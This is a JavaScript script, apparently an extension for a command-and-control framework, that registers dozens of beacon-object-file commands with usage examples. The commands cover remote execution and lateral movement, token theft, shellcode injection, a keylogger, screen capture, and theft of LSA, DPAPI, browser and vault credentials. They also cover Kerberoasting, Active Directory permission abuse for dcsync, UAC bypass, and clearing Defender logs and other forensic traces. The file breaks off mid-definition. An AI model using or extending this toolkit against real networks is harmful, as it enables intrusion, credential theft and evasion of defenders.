var cmd_lnkgenerator = ax.create_command("bof-lnkgenerator", "Create a Windows shortcut (.lnk)", "bof-lnkgenerator C:\\Users\\Public\\Update.lnk C:\\Windows\\System32\\cmd.exe /c calc.exe");
cmd_lnkgenerator.addArgString("lnk", true, "Output .lnk path");
cmd_lnkgenerator.addArgString("target", true, "Shortcut target");
cmd_lnkgenerator.addArgString("arguments", "Target arguments", "");
cmd_lnkgenerator.addArgString("workdir", "Working directory", "");
cmd_lnkgenerator.addArgString("description", "Shortcut description", "");
cmd_lnkgenerator.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr", [
        parsed_json["lnk"], parsed_json["target"], parsed_json["arguments"],
        parsed_json["workdir"], parsed_json["description"]
    ]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "lnkgenerator")}" ${params}`, "BOF: lnkgenerator");
});

var cmd_executesession = ax.create_command("bof-executesession", "Launch a process in another session via WTS token", "bof-executesession 2 C:\\Windows\\System32\\cmd.exe");
cmd_executesession.addArgInt("session", true, "Target session ID");
cmd_executesession.addArgString("command", true, "Command line");
cmd_executesession.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int,cstr", [parsed_json["session"], parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "executesession")}" ${params}`, "BOF: executesession");
});

/* ---- Tier 1 catalog aliases ---------------------------------------- */

var cmd_startwebclient = ax.create_command("bof-startwebclient", "Start the WebClient (WebDAV) service", "bof-startwebclient");
cmd_startwebclient.setPreHook(function (id, cmdline) {
    let params = ax.bof_pack("cstr,cstr,cstr", ["start", "WebClient", ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "svcctl")}" ${params}`, "BOF: svcctl start");
});

var cmd_enumhandles_alias = ax.create_command("bof-EnumHandles", "Per-process handle counts (alias of bof-enumhandles)", "bof-EnumHandles");
cmd_enumhandles_alias.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumhandles")}"`, "BOF: enumhandles");
});

var cmd_processhandles_alias = ax.create_command("bof-ProcessListHandles", "List handles in a process (alias of bof-processhandles)", "bof-ProcessListHandles 1234");
cmd_processhandles_alias.addArgInt("pid", true, "Process ID");
cmd_processhandles_alias.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "processhandles")}" ${params}`, "BOF: processhandles");
});

var cmd_adcs_enum_com = ax.create_command("bof-adcs_enum_com", "Enumerate ADCS CAs and templates (alias)", "bof-adcs_enum_com all");
cmd_adcs_enum_com.addArgString("mode", "all, templates, services or ca", "all");
cmd_adcs_enum_com.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "adcs_enum")}" ${params}`, "BOF: adcs_enum");
});

var cmd_adcs_enum_com2 = ax.create_command("bof-adcs_enum_com2", "Enumerate ADCS CAs and templates (alias)", "bof-adcs_enum_com2 templates");
cmd_adcs_enum_com2.addArgString("mode", "all, templates, services or ca", "all");
cmd_adcs_enum_com2.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "adcs_enum")}" ${params}`, "BOF: adcs_enum");
});

var cmd_dllhijack = ax.create_command("bof-dllhijack", "Find service DLL/path search-order hijack candidates", "bof-dllhijack all");
cmd_dllhijack.addArgString("mode", "services, appinit or all", "services");
cmd_dllhijack.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dllhijack")}" ${params}`, "BOF: dllhijack");
});

/* ------------------------------------------------------------------ */
/* Lateral movement                                                    */
/* ------------------------------------------------------------------ */

var cmd_smbexec = ax.create_command("bof-smbexec", "Remote command execution via temporary SCM service", "bof-smbexec DC01 \"whoami > C:\\Windows\\Temp\\out.txt\"");
cmd_smbexec.addArgString("host", true, "Target host");
cmd_smbexec.addArgString("command", true, "Command line to run");
cmd_smbexec.addArgString("service", "Service name", "bofsmbexec");
cmd_smbexec.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["host"], parsed_json["command"], parsed_json["service"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "smbexec")}" ${params}`, "BOF: smbexec");
});

var cmd_wmiexec = ax.create_command("bof-wmiexec", "Remote execution through Win32_Process::Create", "bof-wmiexec DC01 \"cmd.exe /c whoami\"");
cmd_wmiexec.addArgString("host", true, "Target host or . for local");
cmd_wmiexec.addArgString("command", true, "Command line to run");
cmd_wmiexec.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["host"], parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wmiexec")}" ${params}`, "BOF: wmiexec");
});

var cmd_dcomexec = ax.create_command("bof-dcomexec", "Remote execution through the Shell.Application DCOM object", "bof-dcomexec DC01 cmd.exe \"/c whoami\"");
cmd_dcomexec.addArgString("host", true, "Target host");
cmd_dcomexec.addArgString("command", true, "Executable to launch");
cmd_dcomexec.addArgString("args", "Arguments for the executable", "");
cmd_dcomexec.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["host"], parsed_json["command"], parsed_json["args"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dcomexec")}" ${params}`, "BOF: dcomexec");
});

var cmd_scshell = ax.create_command("bof-scshell", "Fileless execution by reconfiguring an existing service", "bof-scshell DC01 Browser \"cmd.exe /c whoami\"");
cmd_scshell.addArgString("host", true, "Target host or . for local");
cmd_scshell.addArgString("service", true, "Existing service name");
cmd_scshell.addArgString("command", true, "Command line to run");
cmd_scshell.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["host"], parsed_json["service"], parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "scshell")}" ${params}`, "BOF: scshell");
});

var cmd_winrm_exec = ax.create_command("bof-winrm-exec", "Remote execution over native WS-Man (WinHTTP)", "bof-winrm-exec DC01 \"whoami\"");
cmd_winrm_exec.addArgString("host", true, "Hostname, host:port or WS-Man URL");
cmd_winrm_exec.addArgString("command", true, "Command to run");
cmd_winrm_exec.addArgString("user", "Optional username", "");
cmd_winrm_exec.addArgString("password", "Optional password", "");
cmd_winrm_exec.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["host"], parsed_json["command"], parsed_json["user"], parsed_json["password"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "winrm-exec")}" ${params}`, "BOF: winrm-exec");
});

/* ------------------------------------------------------------------ */
/* Token / impersonation                                               */
/* ------------------------------------------------------------------ */

var cmd_maketoken = ax.create_command("bof-maketoken", "Create and impersonate a token from plaintext credentials", "bof-maketoken alice Passw0rd! CORP");
cmd_maketoken.addArgString("user", true, "Username");
cmd_maketoken.addArgString("password", true, "Plaintext password");
cmd_maketoken.addArgString("domain", "Domain or . for local", ".");
cmd_maketoken.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["user"], parsed_json["password"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "maketoken")}" ${params}`, "BOF: maketoken");
});

var cmd_stealtoken = ax.create_command("bof-stealtoken", "Duplicate and impersonate the token of a PID", "bof-stealtoken 1234");
cmd_stealtoken.addArgInt("pid", "Target process ID", 0);
cmd_stealtoken.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "stealtoken")}" ${params}`, "BOF: stealtoken");
});

var cmd_reverttoken = ax.create_command("bof-reverttoken", "Drop thread impersonation with RevertToSelf", "bof-reverttoken");
cmd_reverttoken.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "reverttoken")}"`, "BOF: reverttoken");
});

var cmd_listimpersonation = ax.create_command("bof-listimpersonation", "Show thread impersonation token and process primary token", "bof-listimpersonation");
cmd_listimpersonation.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "listimpersonation")}"`, "BOF: listimpersonation");
});

var cmd_getsystem_svc = ax.create_command("bof-getsystem-svc", "Named-pipe impersonation server, optionally self-coercing the spooler", "bof-getsystem-svc bof_getsystem 30 spoolss");
cmd_getsystem_svc.addArgString("pipe", "Named pipe name", "bof_getsystem");
cmd_getsystem_svc.addArgInt("timeout", "Seconds to wait for a client", 30);
cmd_getsystem_svc.addArgString("coerce", "spoolss to trigger the spooler, empty for passive", "");
cmd_getsystem_svc.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int,cstr", [parsed_json["pipe"], parsed_json["timeout"], parsed_json["coerce"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "getsystem-svc")}" ${params}`, "BOF: getsystem-svc");
});

/* ------------------------------------------------------------------ */
/* Process injection                                                   */
/* ------------------------------------------------------------------ */

var cmd_injectapc = ax.create_command("bof-injectapc", "Queue APC shellcode injection into a process", "bof-injectapc 1234 C:\\Windows\\Temp\\payload.bin");
cmd_injectapc.addArgInt("pid", "Target process ID", 0);
cmd_injectapc.addArgString("file", true, "Shellcode file");
cmd_injectapc.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr", [parsed_json["pid"], parsed_json["file"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "injectapc")}" ${params}`, "BOF: injectapc");
});

var cmd_injectthread = ax.create_command("bof-injectthread", "Remote thread injection through NtCreateThreadEx", "bof-injectthread 1234 C:\\Windows\\Temp\\payload.bin");
cmd_injectthread.addArgInt("pid", "Target process ID", 0);
cmd_injectthread.addArgString("file", true, "Shellcode file");
cmd_injectthread.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr", [parsed_json["pid"], parsed_json["file"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "injectthread")}" ${params}`, "BOF: injectthread");
});

var cmd_earlybird = ax.create_command("bof-earlybird", "APC injection into a suspended process before entry point", "bof-earlybird C:\\Windows\\System32\\notepad.exe C:\\Windows\\Temp\\payload.bin");
cmd_earlybird.addArgString("exe", true, "Executable to spawn suspended");
cmd_earlybird.addArgString("file", true, "Shellcode file");
cmd_earlybird.addArgString("args", "Arguments for the executable", "");
cmd_earlybird.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["exe"], parsed_json["file"], parsed_json["args"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "earlybird")}" ${params}`, "BOF: earlybird");
});

var cmd_ghostwrite = ax.create_command("bof-ghostwrite", "Section-backed injection without WriteProcessMemory", "bof-ghostwrite 1234 C:\\Windows\\Temp\\payload.bin");
cmd_ghostwrite.addArgInt("pid", "Target process ID", 0);
cmd_ghostwrite.addArgString("file", true, "Shellcode file");
cmd_ghostwrite.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr", [parsed_json["pid"], parsed_json["file"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ghostwrite")}" ${params}`, "BOF: ghostwrite");
});

/* ------------------------------------------------------------------ */
/* Credential access                                                   */
/* ------------------------------------------------------------------ */

var cmd_vaultdump = ax.create_command("bof-vaultdump", "Enumerate Windows Vault containers and items", "bof-vaultdump");
cmd_vaultdump.addArgString("vault", "Vault GUID or schema name filter", "");
cmd_vaultdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["vault"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "vaultdump")}" ${params}`, "BOF: vaultdump");
});

var cmd_dpapiblobdec = ax.create_command("bof-dpapiblobdec", "Decrypt a DPAPI blob (hex) in the current user context", "bof-dpapiblobdec 01000000d08c9ddf...");
cmd_dpapiblobdec.addArgString("blob", true, "DPAPI blob as hex");
cmd_dpapiblobdec.addArgString("entropy", "Optional entropy as hex", "");
cmd_dpapiblobdec.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["blob"], parsed_json["entropy"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dpapiblobdec")}" ${params}`, "BOF: dpapiblobdec");
});

var cmd_chromecreds = ax.create_command("bof-chromecreds", "Read saved Chrome / Edge logins from Login Data", "bof-chromecreds all");
cmd_chromecreds.addArgString("browser", "chrome, edge or all", "all");
cmd_chromecreds.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["browser"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "chromecreds")}" ${params}`, "BOF: chromecreds");
});

var cmd_recentfiles = ax.create_command("bof-recentfiles", "Enumerate Recent LNKs and parse jump-list streams", "bof-recentfiles");
cmd_recentfiles.addArgString("directory", "Optional extra directory to list", "");
cmd_recentfiles.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["directory"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "recentfiles")}" ${params}`, "BOF: recentfiles");
});

var cmd_sshagentkeys = ax.create_command("bof-sshagentkeys", "List identities held by the running OpenSSH agent", "bof-sshagentkeys");
cmd_sshagentkeys.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "sshagentkeys")}"`, "BOF: sshagentkeys");
});

/* ------------------------------------------------------------------ */
/* Defense evasion                                                     */
/* ------------------------------------------------------------------ */

var cmd_ppidspoof = ax.create_command("bof-ppidspoof", "Spawn a process with a spoofed parent PID", "bof-ppidspoof 1234 C:\\Windows\\System32\\cmd.exe");
cmd_ppidspoof.addArgInt("ppid", "Parent process ID", 0);
cmd_ppidspoof.addArgString("command", true, "Executable to spawn");
cmd_ppidspoof.addArgString("args", "Optional arguments", "");
cmd_ppidspoof.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,cstr", [parsed_json["ppid"], parsed_json["command"], parsed_json["args"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ppidspoof")}" ${params}`, "BOF: ppidspoof");
});

var cmd_blockdlls = ax.create_command("bof-blockdlls", "Spawn a child with non-Microsoft DLL blocking", "bof-blockdlls C:\\Windows\\System32\\cmd.exe");
cmd_blockdlls.addArgString("command", true, "Executable to spawn");
cmd_blockdlls.addArgString("args", "Optional arguments", "");
cmd_blockdlls.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["command"], parsed_json["args"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "blockdlls")}" ${params}`, "BOF: blockdlls");
});

var cmd_acldeny = ax.create_command("bof-acldeny", "Add a deny ACE to a file or registry key DACL", "bof-acldeny file C:\\Windows\\Temp\\payload.exe S-1-5-32-545");
cmd_acldeny.addArgString("kind", true, "file, dir or reg");
cmd_acldeny.addArgString("path", true, "File path or registry key");
cmd_acldeny.addArgString("trustee", "SID or account name (default Everyone)", "S-1-1-0");
cmd_acldeny.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["kind"], parsed_json["path"], parsed_json["trustee"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "acldeny")}" ${params}`, "BOF: acldeny");
});

var cmd_timestomp = ax.create_command("bof-timestomp", "Overwrite file timestamps with SetFileTime", "bof-timestomp C:\\Windows\\Temp\\payload.exe \"2024-01-01 12:00:00\"");
cmd_timestomp.addArgString("path", true, "Target file");
cmd_timestomp.addArgString("timestamp", "Timestamp, empty for now, or copy", "");
cmd_timestomp.addArgString("source", "Source file for copy", "");
cmd_timestomp.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["path"], parsed_json["timestamp"], parsed_json["source"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "timestomp")}" ${params}`, "BOF: timestomp");
});

var cmd_schtaskshide = ax.create_command("bof-schtaskshide", "Deny Users read access to a scheduled task", "bof-schtaskshide \\Microsoft\\Windows\\MyTask");
cmd_schtaskshide.addArgString("task", true, "Task path, e.g. \\Folder\\Name");
cmd_schtaskshide.addArgString("mode", "Empty to hide, restore to undo", "");
cmd_schtaskshide.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["task"], parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtaskshide")}" ${params}`, "BOF: schtaskshide");
});

/* ------------------------------------------------------------------ */
/* Recon / situational awareness (extended)                            */
/* ------------------------------------------------------------------ */

var cmd_screenspy = ax.create_command("bof-screenspy", "Repeated screenshot capture at a fixed interval", "bof-screenspy C:\\Windows\\Temp\\shots 5 5");
cmd_screenspy.addArgString("directory", "Output directory (empty = %TEMP%\\bof_screenspy)", "");
cmd_screenspy.addArgInt("interval", "Seconds between captures", 5);
cmd_screenspy.addArgInt("count", "Number of captures", 5);
cmd_screenspy.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int,int", [parsed_json["directory"], parsed_json["interval"], parsed_json["count"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "screenspy")}" ${params}`, "BOF: screenspy");
});

var cmd_keylogger = ax.create_command("bof-keylogger", "Low-level keyboard hook that flushes after N seconds", "bof-keylogger 30");
cmd_keylogger.addArgInt("seconds", "Capture duration", 30);
cmd_keylogger.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int", [parsed_json["seconds"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "keylogger")}" ${params}`, "BOF: keylogger");
});

var cmd_browserhist = ax.create_command("bof-browserhist", "Read recent Chrome / Edge history entries", "bof-browserhist all 50");
cmd_browserhist.addArgString("browser", "chrome, edge or all", "all");
cmd_browserhist.addArgInt("count", "Maximum entries", 50);
cmd_browserhist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["browser"], parsed_json["count"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "browserhist")}" ${params}`, "BOF: browserhist");
});

var cmd_findcreds = ax.create_command("bof-findcreds", "Recursive filename hunt plus regex content grep", "bof-findcreds C:\\Users 6 \"(password|passwd)\\s*[:=]\"");
cmd_findcreds.addArgString("root", "Directory or file to scan (empty = %USERPROFILE%)", "");
cmd_findcreds.addArgInt("depth", "Maximum directory depth", 6);
cmd_findcreds.addArgString("regex", "Optional content regex (replaces built-in keywords)", "");
cmd_findcreds.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int,cstr", [parsed_json["root"], parsed_json["depth"], parsed_json["regex"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "findcreds")}" ${params}`, "BOF: findcreds");
});

/* ------------------------------------------------------------------ */
/* Active Directory / Kerberos                                        */
/* ------------------------------------------------------------------ */

var cmd_spnroast = ax.create_command("bof-spnroast", "Request Kerberoastable service tickets with SSPI", "bof-spnroast");
cmd_spnroast.addArgString("spn", "Optional single SPN to roast", "");
cmd_spnroast.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["spn"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "spnroast")}" ${params}`, "BOF: spnroast");
});

var cmd_asreproast = ax.create_command("bof-asreproast", "Find AS-REP roastable accounts (no pre-auth)", "bof-asreproast");
cmd_asreproast.addArgString("filter", "Optional sAMAccountName / UPN substring", "");
cmd_asreproast.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "asreproast")}" ${params}`, "BOF: asreproast");
});

var cmd_gpocheck = ax.create_command("bof-gpocheck", "Enumerate GPOs, links and decrypt cpassword values", "bof-gpocheck");
cmd_gpocheck.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "gpocheck")}"`, "BOF: gpocheck");
});

var cmd_trustdump = ax.create_command("bof-trustdump", "Map domain trusts with DsEnumerateDomainTrusts", "bof-trustdump");
cmd_trustdump.addArgString("domain", "Domain to query (empty = local)", "");
cmd_trustdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "trustdump")}" ${params}`, "BOF: trustdump");
});

/* ------------------------------------------------------------------ */
/* Utility / OPSEC housekeeping                                       */
/* ------------------------------------------------------------------ */

var cmd_selfdelete = ax.create_command("bof-selfdelete", "Delete the agent image on reboot or via a helper", "bof-selfdelete reboot");
cmd_selfdelete.addArgString("mode", "reboot, force or empty", "");
cmd_selfdelete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "selfdelete")}" ${params}`, "BOF: selfdelete");
});

var cmd_prefetchdel = ax.create_command("bof-prefetchdel", "Delete prefetch entries for a binary", "bof-prefetchdel mimikatz.exe");
cmd_prefetchdel.addArgString("name", true, "Binary name or full path");
cmd_prefetchdel.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["name"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "prefetchdel")}" ${params}`, "BOF: prefetchdel");
});

var cmd_threadhide = ax.create_command("bof-threadhide", "Hide the current thread from debuggers", "bof-threadhide");
cmd_threadhide.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "threadhide")}"`, "BOF: threadhide");
});

var cmd_clearmplog = ax.create_command("bof-clearmplog", "Clear Windows Defender event logs", "bof-clearmplog all");
cmd_clearmplog.addArgString("channel", "Channel name, all, or empty for Defender/Operational", "");
cmd_clearmplog.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["channel"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "clearmplog")}" ${params}`, "BOF: clearmplog");
});

/* ------------------------------------------------------------------ */
/* AD ACL / credential primitives (extended)                           */
/* ------------------------------------------------------------------ */

var cmd_dacledit = ax.create_command("bof-dacledit", "Edit an AD object DACL (dcsync/genericall/writeowner/remove)", "bof-dacledit WS01$ ATTACKER$ dcsync");
cmd_dacledit.addArgString("target", true, "Target DN or sAMAccountName");
cmd_dacledit.addArgString("trustee", true, "Trustee DN, account or SID");
cmd_dacledit.addArgString("mode", "dcsync, genericall, writeowner or remove", "dcsync");
cmd_dacledit.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["target"], parsed_json["trustee"], parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dacledit")}" ${params}`, "BOF: dacledit");
});

var cmd_shadowcred = ax.create_command("bof-shadowcred", "Write msDS-KeyCredentialLink shadow credentials", "bof-shadowcred WS01$");
cmd_shadowcred.addArgString("target", true, "Target DN or sAMAccountName");
cmd_shadowcred.addArgString("blob", "Prebuilt KeyCredential blob (hex/base64), remove, or empty to generate", "");
cmd_shadowcred.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["blob"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "shadowcred")}" ${params}`, "BOF: shadowcred");
});

var cmd_rbcd = ax.create_command("bof-rbcd", "Configure resource-based constrained delegation", "bof-rbcd WS01$ ATTACKER$");
cmd_rbcd.addArgString("target", true, "Target computer account");
cmd_rbcd.addArgString("trustee", "Trustee account or remove", "");
cmd_rbcd.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["trustee"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "rbcd")}" ${params}`, "BOF: rbcd");
});

var cmd_dnsdump = ax.create_command("bof-dnsdump", "Dump AD-integrated DNS records over LDAP", "bof-dnsdump");
cmd_dnsdump.addArgString("nc", "Optional naming context override", "");
cmd_dnsdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["nc"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dnsdump")}" ${params}`, "BOF: dnsdump");
});

var cmd_groupmanagedpw = ax.create_command("bof-groupmanagedpw", "Read a gMSA password and derive its NTLM hash", "bof-groupmanagedpw svc_sql$");
cmd_groupmanagedpw.addArgString("account", true, "gMSA sAMAccountName or DN");
cmd_groupmanagedpw.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["account"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "groupmanagedpw")}" ${params}`, "BOF: groupmanagedpw");
});

/* ------------------------------------------------------------------ */
/* Credential access (extended)                                        */
/* ------------------------------------------------------------------ */

var cmd_lsasecrets = ax.create_command("bof-lsasecrets", "Enumerate and decrypt LSA secret slots", "bof-lsasecrets");
cmd_lsasecrets.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "lsasecrets")}"`, "BOF: lsasecrets");
});

var cmd_dpapimasterkey = ax.create_command("bof-dpapimasterkey", "Decrypt a user DPAPI masterkey with its password", "bof-dpapimasterkey C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Protect\\S-1-5-21-... S-1-5-21-... Passw0rd!");
cmd_dpapimasterkey.addArgString("path", true, "Masterkey file or Protect directory");
cmd_dpapimasterkey.addArgString("sid", true, "User SID");
cmd_dpapimasterkey.addArgString("password", "User plaintext password", "");
cmd_dpapimasterkey.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["path"], parsed_json["sid"], parsed_json["password"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dpapimasterkey")}" ${params}`, "BOF: dpapimasterkey");
});

var cmd_vaultdump_full = ax.create_command("bof-vaultdump-full", "Retrieve Windows Vault items including authenticators", "bof-vaultdump-full");
cmd_vaultdump_full.addArgString("vault", "Vault GUID or schema name filter", "");
cmd_vaultdump_full.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["vault"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "vaultdump-full")}" ${params}`, "BOF: vaultdump-full");
});

var cmd_chromecreds_abe = ax.create_command("bof-chromecreds-abe", "Chrome/Edge login extraction with App-Bound Encryption", "bof-chromecreds-abe all");
cmd_chromecreds_abe.addArgString("browser", "chrome, edge or all", "all");
cmd_chromecreds_abe.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["browser"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "chromecreds-abe")}" ${params}`, "BOF: chromecreds-abe");
});

/* ------------------------------------------------------------------ */
/* Escalation / persistence / evasion (extended)                       */
/* ------------------------------------------------------------------ */

var cmd_uacbypass = ax.create_command("bof-uacbypass", "HKCU ms-settings auto-elevation UAC bypass", "bof-uacbypass \"cmd.exe /c whoami > C:\\Windows\\Temp\\uac.txt\"");
cmd_uacbypass.addArgString("command", true, "Payload command line");
cmd_uacbypass.addArgString("method", "fodhelper or computerdefaults", "fodhelper");
cmd_uacbypass.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["command"], parsed_json["method"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "uacbypass")}" ${params}`, "BOF: uacbypass");
});

var cmd_printspoofer = ax.create_command("bof-printspoofer", "SpoolSS coercion plus named-pipe SYSTEM impersonation", "bof-printspoofer \"cmd.exe /c whoami\"");
cmd_printspoofer.addArgString("command", "Command to run as SYSTEM (empty to only report the token)", "");
cmd_printspoofer.addArgString("pipe", "Named pipe name", "bof_spool");
cmd_printspoofer.addArgInt("timeout", "Seconds to wait for the spooler", 20);
